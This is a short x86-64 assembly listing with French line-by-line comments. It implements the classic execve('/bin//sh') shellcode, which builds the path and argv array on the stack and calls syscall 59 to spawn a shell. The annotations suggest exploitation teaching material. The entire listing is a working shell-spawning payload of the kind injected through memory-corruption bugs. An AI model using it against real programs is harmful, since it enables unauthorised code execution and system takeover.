section .text
global _start
    _start:
      xor  rdx, rdx       ; Met rdx à 0 (utilisé pour envp = NULL)
      push rdx            ; Pousse le terminateur nul sur la pile
      mov rax, '/bin//sh' ; Charge la chaîne sur 8 octets (le double slash '//' garantit l'alignement)
      push rax            ; Pousse la chaîne sur la pile
      mov rdi, rsp        ; 1er argument d'execve : pointeur vers la chaîne au sommet de la pile

      push rdx            ; Pousse NULL (fin du tableau argv) sur la pile
      push rdi            ; Pousse le pointeur vers '/bin/sh' (argv[0]) sur la pile
      mov rsi, rsp        ; 2e argument d'execve : pointeur vers le tableau argv ([&/bin/sh, NULL])

    xor  rax, rax       ; Met rax à 0
    mov  al, 59         ; Place 59 dans le registre de bas niveau al (syscall execve)
    syscall             ; Déclenche le syscall execve pour obtenir un shell